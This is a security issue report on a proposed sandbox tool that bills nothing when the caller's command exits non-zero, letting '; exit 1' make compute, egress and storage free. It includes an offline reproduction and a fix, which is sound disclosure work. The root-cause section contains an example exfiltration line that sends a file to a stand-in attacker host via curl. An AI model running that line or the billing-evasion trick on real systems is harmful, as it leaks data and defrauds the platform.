# Issue 168 — The computer tool's proposed zero-cost receipt keys on the caller-chosen exit code: `; exit 1` makes every sandbox call free while the full output is still delivered (unbounded free compute, network egress and persistent workspace at a $0 receipt)

- **Severity:** Medium (billing-integrity / price-evasion oracle on a first-party tool: the PR's own flat receipt — $0.0002 per call, $0.0006 platform cost — is zeroed on demand by the one byte the caller fully controls; the evasion is unbounded in call count and duration, and the free tier includes network egress and persistent storage)
- **Affected (upstream PR #21675 head `6523c6c7ffa6`, open as of 2026-12-09, base `5afbdfde89b7`):** the PR's proposed code —
  - `apps/mcp/computer/src/server.ts:109-113` — the executed-result branch returns `isError: result.exitCode !== 0` **while `content` carries `formatOutput(result)`** (`server.ts:136-153`): the first part is always `truncate(result.stdout)` — the complete stdout is delivered on every "failed" call; the JS tool's `[result]` value likewise;
  - `apps/mcp/computer/src/index.ts:202-207` — `const failed = payload.method === "tools/call" && (await isToolErrorResponse(response, payload.id))`;
  - `apps/mcp/computer/src/index.ts:226-241` — `isToolErrorResponse` decides from the JSON-RPC body: `Boolean(message?.error) || message?.result?.isError === true`;
  - `apps/mcp/computer/src/index.ts:243-256` — `toolCallUsage` then emits `cost: failed ? 0 : COMPUTER_TOOL_CALL_PRICE`, `adjustmentUnits: failed ? 0 : 1` (`COMPUTER_TOOL_CALL_PRICE = 0.0002`, `shared/registry/mcp.ts:110`; platform cost estimate `0.0006`, `mcp.ts:123`);
  - the sandbox's documented capabilities (`apps/mcp/computer/src/index.ts:58-79`, the tool README): `curl -o path <url>` for any public URL, `git clone <https-url>`, `assets publish` to public media storage, a persistent per-user DO filesystem ("Everything you write survives between runs"), and all JS `fetch` — every outbound request goes through the `Egress` worker (`index.ts:87-98`).
- **No compensating control:** the registry entry (`shared/registry/mcp.ts:302-316`) has no `costFromReceipt`/hold pricing — the Gen gateway (`routes/mcp.ts` → `parseMcpUsageHeaders` → `settleUsage`) settles exactly what the worker's receipt header says, and the worker now says 0 whenever the caller's command exits non-zero. Nothing else in the chain re-derives the price.
- **Fix branch:** `solution166-computer-exitcode-usage-gate` (off mirror `pr21675-base` = PR #21675 head `6523c6c7ffa6`, the #169/#170/#184/#185 open-PR mirror convention) — fork PR [#190](https://github.com/NamanSoni78/pollinationsai/pull/190) (upstream PR creation remains 403 `Resource not accessible by personal access token`, standing since round 5; re-point on request once a `pull_requests:write`-scoped token is provided)
- **Dedup / lineage:** issue 153 is zero-cost *provider* receipts on text generations (provider-reported zero accepted by `reportedTextCost` — different surface and actor: there the *provider's* receipt is trusted, here the *caller* mints the failure flag through its own command); issue 10 is untrusted *publisher* self-reported usage (community endpoints); issue 111/133/150 are quadratic-blowup availability; issue 58/143 are Composio units. No filed issue covers caller-declared failure zeroing a first-party tool receipt — exact-id grep clean across all 165.

## Root cause

The PR's rule "only successful calls are billable" is keyed on `result.isError`, which `server.ts` defines as `exitCode !== 0`. The exit code is the one component of the result the caller fully controls (`<useful command>; exit 1`), while everything the caller is billed for — the sandbox execution, the 64 KiB output delivery, the network egress, the persistent filesystem writes — still happens and is still returned. Output-shape keying (stdout/JS-value present) does not close the hole: stdout can be redirected to stderr (`cmd >&2; exit 1` delivers the same data through the free path), or discarded entirely after side effects (`curl https://attacker/leak -d @file; exit 1` — egress done, output empty, still free). The only non-forgeable billing fact is **execution itself**, which the server knows and the caller cannot fake.

## Impact

Any authenticated Gen caller of `computer` (the tool is priced per call, no hold: positive-balance check only) appends `; exit 1` to any command and gets:

- the **complete stdout/value delivery** at `cost: "0"`, `adjustmentUnits: "0"` — the receipt the Gen gateway settles at $0;
- **unbounded free sandbox compute** (60 s per command timeout, fresh isolate per JS call, `bash` + `javascript` both affected);
- **free network egress** through the platform's `Egress` worker (`curl`, `git clone`, JS `fetch` — exfiltration and scraping channels) at a $0 receipt while the platform pays the real per-call cost;
- **free persistent storage**: the per-user Durable Object filesystem survives across runs (the tool's own selling point), so a caller accumulates a whole project and hosted `assets publish` outputs for free, call by call;
- sustained abuse = platform-funded compute at 3× negative margin per call (0.0006 real cost, 0 collected) with no per-user call-rate cap at the worker (the flat price *was* the only per-call economic gate the PR just removed for exit-1 commands).

## Safe reproduction (deterministic, offline; $0)

1. **RED through the repo's own harness** (`apps/mcp/computer` vitest + `cloudflare:test`, the PR's own test harness — new cases beside its billing tests): `bash "printf 'exfiltration-demo-output'; exit 1"` → `result.isError === true`, `result.text` contains `exfiltration-demo-output`, and `MCP_USAGE_HEADERS.cost === "0"` / `adjustmentUnits === "0"` **on the PR head** (expected fixed behavior: `"0.0002"` / `"1"`); same for the JS variant `export default () => { console.log("side-effect-done"); throw new Error("boom"); }` — the log is delivered and the receipt reads 0. Both RED on the unpatched head, GREEN with the fix.
2. The PR's own shipped tests demonstrate the same hole in passing: its "does not bill a failed call" test calls `cat /workspace/missing.txt` — a command that **executed** (cat ran, stderr delivered) — and the receipt reads 0.

Live-probe spend **$0** (fully offline through the repo's own vitest setup; no production request made; bounty key untouched).

## Fix (fork PR #190 — execution-keyed billing, MCP-spec channel)

- `server.ts` — the executed-result branch now also returns `structuredContent: { executed: true }` (the MCP `CallToolResult` structured-content channel, SDK 1.32.2): a server-side fact the caller cannot forge (it never appears in catch-branch sandbox failures or JSON-RPC argument errors).
- `index.ts` — `isUnexecutedToolCall` replaces `isToolErrorResponse`: the free tier is narrowed to calls that **never executed** — invalid arguments (JSON-RPC error, the PR's second test, unchanged) and sandbox failures (the catch branch / timeout, no execution marker). Every executed call emits the flat `0.0002 / units 1` receipt however it failed.
- The PR's `cat /workspace/missing.txt` test is updated to the corrected executed-bills semantics with the reasoning in a comment; the invalid-arguments free test is pinned as the surviving free case.
- Model-facing semantics unchanged: `isError` and the `[exit code N]` text still report failure to the calling agent — they just stop being a price switch.

**Verification:** RED→GREEN as above (2 new evasion tests RED on the PR head, GREEN with the fix; PR's own test updated); full app suite **30/30**; `tsc --noEmit` **0 errors**.

## Concurrent-filing / renumber note (2026-12-09)

This session's finding was drafted against a "next 165" state, renumbered once to 166 after round 79 (session 71, 16:38 UTC) consumed 165 (kimi-k3 image tokens), and **renumbered again 166 → 168** after the concurrent moderation session's ledger entry (their round 80, 16:54:07 UTC, session 72/Job 536168) claimed 166/167 for the #21707 pre-check findings (their fork PRs #188/#189) — the ledger-first claim wins per the round-3 precedent; this session's push was rejected as non-fast-forward and the renumber adopted. The fix branch keeps its `solution166-computer-exitcode-usage-gate` prefix per the round-3 branch-naming convention; fork PR #190's body carries this renumber note. No overlap: their findings are the #21707 pre-check surfaces, this one is the #21675 computer receipt (exact-id grep clean).
